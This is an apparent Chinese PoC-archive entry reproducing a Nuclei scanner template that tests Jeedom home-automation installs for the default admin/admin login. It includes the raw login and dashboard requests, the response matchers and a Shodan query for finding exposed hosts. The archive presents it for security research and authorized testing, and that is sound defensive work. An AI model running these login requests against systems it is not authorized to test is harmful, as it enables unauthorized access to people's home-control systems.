---
title: 'jeedom-default-login: Jeedom - Default Login'
cve: ''
severity: 高危
type: ''
vendor: jeedom
product: Jeedom
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jeedom/jeedom-default-login.yaml
biupoc_url: https://poc.biu.life/ti/g7MJtzPAO1XTY2KC5YU3Su5K_yeXG9yCvF3t69mqYwJcyKidhtEQwyibszIVVKW68pwe1FGp8FFJyA
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jeedom/jeedom-default-login.yaml
- https://doc.jeedom.com/en_US/howto/reset.password
- https://doc.jeedom.com/en_US/core/4.4/faq
- https://doc.jeedom.com/en_US/core/3.3/faq
- https://github.com/projectdiscovery/nuclei-templates
- https://doc.jeedom.com/en_US/installation/rpi
---

# jeedom-default-login: Jeedom - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g7MJtzPAO1XTY2KC5YU3Su5K_yeXG9yCvF3t69mqYwJcyKidhtEQwyibszIVVKW68pwe1FGp8FFJyA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jeedom
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jeedom default login has been detected.

## PoC

```yaml
id: jeedom-default-login

info:
  name: Jeedom - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Jeedom default login has been detected.
  classification:
    cpe: cpe:2.3:a:jeedom:jeedom:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: jeedom
    product: jeedom
    shodan-query: title:"Jeedom"
  tags: jeedom,default-login,misconfig,vuln
variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /core/ajax/user.ajax.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        action=login&username={{username}}&password={{password}}&twoFactorCode=&storeConnection=0
      - |
        GET /index.php?v=d&p=dashboard HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_1
        words:
          - 'state":"ok'
          - 'result":'
        condition: and

      - type: word
        part: body_2
        words:
          - "logout=1"
          - "Plugins</span>"
        condition: and
# digest: 490a0046304402203a8359ed38095b4ace04cf8f7641e7dbd20a705a125be23abefa9b313b1e637d02202bae1e4e46ae9ac51c2c882e15c2dfc665adb24edc166c1a4988819f47c24939:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jeedom-default-login-jeedom-default-login.yaml`](../../pocs/2025/2025_jeedom-default-login-jeedom-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jeedom/jeedom-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jeedom/jeedom-default-login.yaml
- https://doc.jeedom.com/en_US/howto/reset.password
- https://doc.jeedom.com/en_US/core/4.4/faq
- https://doc.jeedom.com/en_US/core/3.3/faq
- https://github.com/projectdiscovery/nuclei-templates
- https://doc.jeedom.com/en_US/installation/rpi
